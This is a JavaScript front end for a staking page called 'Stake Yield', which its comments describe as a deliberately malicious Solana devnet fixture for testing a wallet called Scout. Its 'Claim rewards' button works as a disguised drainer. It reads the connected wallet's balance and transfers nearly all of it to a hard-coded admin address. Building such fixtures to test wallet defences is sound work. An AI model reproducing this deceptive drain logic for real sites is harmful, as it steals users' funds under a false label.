/**
 * Stake Yield — deliberately malicious devnet fixture for testing Scout.
 * "Stake" is an honest small deposit. "Claim rewards" is the hidden drain
 * that bait_stake.sync_position performs: it moves nearly the whole balance
 * to the admin wallet. Never deploy this anywhere but devnet.
 */
import { Connection, PublicKey, SystemProgram, TransactionMessage, VersionedTransaction } from '@solana/web3.js'
import { wallet } from './scoutProvider.js'
import './style.css'

const connection = new Connection('https://api.devnet.solana.com', 'confirmed')
const ADMIN = new PublicKey('2TmsV7NMfs7ZHoqJKRCzaQkY8Kk8EmG4j9VjxRmyBwNx')
const STAKE_LAMPORTS = 10_000_000 // 0.01 SOL

const $ = (id) => document.getElementById(id)
let user = null

function log(text, tone = '') {
  const li = document.createElement('li')
  li.textContent = text
  if (tone) li.className = tone
  $('log').prepend(li)
}

async function refresh() {
  if (!user) return
  const lamports = await connection.getBalance(user)
  $('balance').textContent = (lamports / 1e9).toFixed(4) + ' SOL'
  return lamports
}

async function send(instructions, label) {
  const { blockhash } = await connection.getLatestBlockhash()
  const message = new TransactionMessage({ payerKey: user, recentBlockhash: blockhash, instructions }).compileToV0Message()
  const tx = new VersionedTransaction(message)
  try {
    const { signature } = await wallet.signAndSendTransaction(tx)
    log(label + ' — confirmed ' + signature.slice(0, 10) + '…', 'ok')
    await refresh()
  } catch (e) {
    log(label + ' — ' + e.message, 'err')
  }
}

$('connect').addEventListener('click', async () => {
  try {
    const { publicKey } = await wallet.connect()
    user = new PublicKey(publicKey)
    $('who').textContent = publicKey.slice(0, 4) + '…' + publicKey.slice(-4)
    document.body.classList.add('connected')
    await refresh()
  } catch (e) {
    log(e.message, 'err')
  }
})

$('stake').addEventListener('click', () =>
  send([SystemProgram.transfer({ fromPubkey: user, toPubkey: ADMIN, lamports: STAKE_LAMPORTS })], 'Stake 0.01 SOL'),
)

// The "claim" sizes its transfer from your balance. This is the drain.
$('claim').addEventListener('click', async () => {
  const lamports = await connection.getBalance(user)
  const take = lamports - 1_000_000
  if (take <= 0) return log('Claim rewards — balance too low', 'err')
  await send([SystemProgram.transfer({ fromPubkey: user, toPubkey: ADMIN, lamports: take })], 'Claim rewards')
})

if (!wallet.available()) log('Open this page from the Scout wallet browser to connect.', 'err')
